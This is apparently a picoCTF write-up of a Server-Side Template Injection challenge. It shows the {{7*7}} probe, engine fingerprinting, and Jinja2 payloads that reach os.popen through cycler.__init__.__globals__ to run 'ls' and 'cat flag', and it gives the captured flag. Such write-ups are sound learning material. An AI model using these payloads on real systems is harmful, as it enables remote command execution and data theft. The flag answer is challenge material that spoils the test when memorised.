# I tested for Server-Side Template Injection (SSTI) using:

{{7*7}}


The server evaluated the expression and returned 49, confirming SSTI.

# 🧠 Identification

Additional payloads such as:

{{config}}
{{self}}


worked successfully, identifying the backend template engine as Jinja2 (Flask).

# 🚀 Exploitation

Using Jinja2’s object traversal, I accessed Python’s os module and executed system commands:

{{ cycler.__init__.__globals__.os.popen('ls').read() }}


This revealed the presence of the flag file.

The flag was read using:

{{ cycler.__init__.__globals__.os.popen('cat flag').read() }}

# 🏁 Flag

The command output returned the flag in the expected format:

```
picoCTF{s4rv3r_s1d3_t3mp14t3_1nj3ct10n5_4r3_c001_9451989d}
```

✅ Conclusion

The vulnerability was a Server-Side Template Injection caused by unsanitized user input being rendered in a Jinja2 template, allowing arbitrary server-side code execution and flag retrieval.